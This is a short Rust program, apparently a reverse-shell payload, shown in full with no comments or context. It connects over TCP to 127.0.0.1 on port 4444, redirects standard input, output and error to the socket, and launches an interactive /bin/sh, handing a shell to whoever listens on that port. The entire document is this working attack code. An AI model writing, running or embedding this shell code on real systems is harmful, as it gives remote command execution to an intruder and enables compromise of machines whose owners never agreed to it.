use std::net::TcpStream;
use std::process::Command;
use std::os::fd::AsFd;
use rustix::stdio::dup2_stdin;
use rustix::stdio::dup2_stdout;
use rustix::stdio::dup2_stderr;

fn main() -> Result<(), Box<dyn std::error::Error>> {
    let stream = TcpStream::connect("127.0.0.1:4444")?;
    let socketfd = stream.as_fd();
    
    let _ = dup2_stdin(socketfd)?; 
    let _ = dup2_stdout(socketfd)?; 
    let _ = dup2_stderr(socketfd)?; 

    let _ = Command::new("/bin/sh")
        .arg("-i")
        .status()?;

    Ok(())
}
